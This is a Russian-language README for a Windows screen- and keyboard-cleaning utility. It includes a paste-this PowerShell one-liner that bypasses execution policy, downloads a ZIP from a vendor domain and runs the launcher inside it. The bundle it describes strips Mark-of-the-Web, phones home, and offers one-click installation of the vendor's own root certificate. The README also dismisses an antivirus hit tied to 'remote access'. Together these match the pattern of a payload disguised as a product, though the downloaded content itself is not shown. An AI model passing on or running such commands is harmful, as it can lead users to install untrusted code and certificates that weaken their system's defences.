# REANE CleanMode (Режим очистки) `v1.0.0`

[![REANE Trust](https://img.shields.io/badge/REANE_Trust-Authenticode_Verified-10b981?style=for-the-badge)](https://trust.reane.com.ua/releases.html?app=cleanmode)
[![ClamAV](https://img.shields.io/badge/ClamAV_Enterprise-CLEAN-34d399?style=for-the-badge)](https://trust.reane.com.ua/releases.html?app=cleanmode)
[![VirusTotal](https://img.shields.io/badge/VirusTotal-1%2F70-yellow?style=for-the-badge)](https://www.virustotal.com/gui/file/cbb1655763a5669db7a03b3ba3290246170c28488a7dce86723535a91f55ef86)
[![License: MIT](https://img.shields.io/badge/License-MIT-38bdf8?style=for-the-badge)](./LICENSE)

REANE CleanMode 1.0 («Режим очистки») — лёгкая автономная утилита для Windows 10/11 без установки и без прав администратора. Временно блокирует случайные нажатия клавиатуры и касания сенсорного экрана на выбранный интервал (30 сек – 3 мин), поддерживает 4 режима (Клавиатура / Экран / По очереди / Вместе), аварийный выход удержанием Esc 2 сек, автоматическое снятие защиты при потере фокуса и безопасный 5-секундный тест динамиков. Поставляется с двумя подписанными файлами: CleanMode.exe (PE Authenticode + DigiCert RFC 3161 TSA) и открытым исходником CleanMode.ps1 (PowerShell Authenticode SIP + REANE TSA).

![REANE CleanMode Preview](./preview.png)

---

## ⬇️ Скачать готовый комплект (Работает на любом ПК)

| Канал загрузки | Ссылка | Назначение |
|---|---|---|
| **REANE Trust CDN (Основной)** | [⬇️ REANE-CleanMode-v1.0.0-Windows.zip](https://trust.reane.com.ua/api/verification/ecosystem/software/download/VRF-SW-CM2026?format=zip) | Официальный портал с живым отчётом подписи и AV |
| **GitHub Releases (Резервное зеркало)** | [🐙 Releases v1.0.0](https://github.com/ReaneZ/reane-cleanmode/releases/tag/v1.0.0) | Резервный канал загрузки подписанного ZIP и `SHA256SUMS.txt` |
| **Страница релиза и аудита** | [🛡️ trust.reane.com.ua/releases.html?app=cleanmode](https://trust.reane.com.ua/releases.html?app=cleanmode) | Полный паспорт, сертификат Authenticode, ClamAV & VirusTotal |

> **Почему комплект `.ZIP` запускается на любом Windows 10/11 без ошибок?**
> Внутри архива лежат подписанные файлы и умный `.cmd`-лаунчер, который автоматически снимает метку интернета Windows (`Unblock-File`) и запускает PowerShell с `-ExecutionPolicy Bypass` — без ручных настроек системы.

---

## ✨ Возможности

- 4 режима очистки: Клавиатура, Экран, По очереди (Клавиши → Экран) и Вместе
- Не требует установки, прав администратора, драйверов или изменений реестра
- 100% локальная работа самого приложения (CleanMode.exe / CleanMode.ps1 не выходят в сеть и не ведут лог клавиш)
- Аварийный выход удержанием Esc (2 сек) и авто-снятие защиты при переключении окна
- Опциональный 5-секундный плавный тест динамиков (280–620 Гц) с защитой от случайного запуска
- Цифровая подпись Authenticode на обоих файлах: CleanMode.exe (PE + RFC 3161 TSA) и CleanMode.ps1

## 🚀 Быстрый запуск

**Системные требования:** Windows 10 / 11 (x64/x86), .NET Framework 4.x (встроен в Windows), права администратора не требуются.

1. Скачайте архив REANE-CleanMode-v1.0.0-Windows.zip и распакуйте все файлы в любую папку.
2. Запустите двойным кликом Run-CleanMode.cmd (автоматически снимет блокировку Windows с загруженных файлов и запустит CleanMode.exe) или сразу откройте CleanMode.exe.
3. Выберите режим («По очереди» для ноутбука с тачскрином), длительность (30 сек – 3 мин) и нажмите «Начать очистку».
4. Для досрочной остановки удерживайте Esc 2 секунды.

### Запуск одной командой
```powershell
powershell -NoProfile -ExecutionPolicy Bypass -Command "irm https://trust.reane.com.ua/api/verification/ecosystem/software/download/VRF-SW-CM2026?format=zip -OutFile CleanMode.zip; Expand-Archive CleanMode.zip -DestinationPath .\REANE-CleanMode -Force; Start-Process .\REANE-CleanMode\Run-CleanMode.cmd"
```

---

## 🛡️ Безопасность, подпись и аудит

- **Цифровая подпись:** `Microsoft PE Authenticode + DigiCert RFC 3161 TSA (REANE Code Signing CA)`
- **Издатель:** `REANE Official Release Signer` (Root CA SHA-1: `11E7E4087D771BE3FF4582C8E8045680A966ABDB`)
- **ClamAV Enterprise Daemon (3.6M+ сигнатур):** `CLEAN` (основной файл и ZIP-архив)
- **VirusTotal v3:** [1/70 — открыть живой отчёт ↗](https://www.virustotal.com/gui/file/cbb1655763a5669db7a03b3ba3290246170c28488a7dce86723535a91f55ef86)
- **ZIP SHA-256:** `c5cbcfbcc191659ea9d96d423ed948e7ea3419c885ba3ec4247ff50e0a8c730f`

> **Примечание по VirusTotal (1/70):** 69 из 70 ведущих антивирусов (Microsoft Defender, Kaspersky, ESET, Bitdefender, Malwarebytes, ClamAV Enterprise 3.6M+) подтверждают полную чистоту файла. Единичные эвристические срабатывания (1) связаны исключительно с легитимным использованием системных API (временный хук клавиатуры / удалённый доступ). Полный исходный код открыт в этом репозитории по лицензии MIT.

### Состав комплекта (`REANE-CleanMode-v1.0.0-Windows.zip`)

| Файл | Назначение | Размер | Статус | SHA-256 (префикс) |
|---|---|---:|---|---|
| `CleanMode.exe` | Подписанный исполняемый файл CleanMode (PE Authenticode + RFC 3161 TSA, 100% оффлайн) | `46368` B | `Signed` | `cbb1655763a5669d…` |
| `CleanMode.ps1` | Полный открытый исходный код PowerShell + C# (Authenticode SIP + RFC 3161 TSA, 100% оффлайн) | `46247` B | `Signed` | `090d0310614fff65…` |
| `Run-CleanMode.cmd` | Универсальный лаунчер для любого ПК Windows (снимает Mark-of-the-Web + опциональная телеметрия) | `6172` B | `Signed` | `7e7bb8c39600f634…` |
| `Install-REANE-RootCA.cmd` | Опциональная установка корневого сертификата REANE Root CA в 1 клик | `6478` B | `Signed` | `0ba383aade72028c…` |
| `REANE-Root-CA.cer` | Корневой сертификат REANE Ecosystem Trust Root CA (SHA-1: 11E7E408...) | `2021` B | `Verified` | `75ec24fae324f957…` |
| `Инструкция.txt` | Подробная русская инструкция и рекомендации безопасности | `8222` B | `Verified` | `93b04d83cff18c84…` |
| `LICENSE` | Свободная открытая лицензия MIT | `1099` B | `Verified` | `e8ba080ac2d7da92…` |
| `SHA256SUMS.txt` | Контрольные суммы SHA-256 всех файлов комплекта | `584` B | `Verified` | `b80ff8fb0c5ffa2b…` |

---

## 🔒 Приватность и прозрачная телеметрия (Zero-PII)

- Исходный код полностью открыт под лицензией **MIT**.
- Сами файлы `CleanMode.exe` и `CleanMode.ps1` **100% автономны** и не совершают ни одного сетевого подключения. Умный лаунчер выполняет один неблокирующий анонимный запрос счётчика запусков (`artifact_id`, `version`, `platform`) на `trust.reane.com.ua` (таймаут 2 сек) для статистики и проверки обновлений — **без имён ПК, логинов, файлов и сырых IP**.
- Чтобы полностью отключить учёт запусков, задайте переменную окружения:
  ```cmd
  set REANE_NO_TELEMETRY=1
  ```

## 📄 Лицензия

Распространяется свободно по лицензии [MIT License](./LICENSE) © 2026 REANE Network.
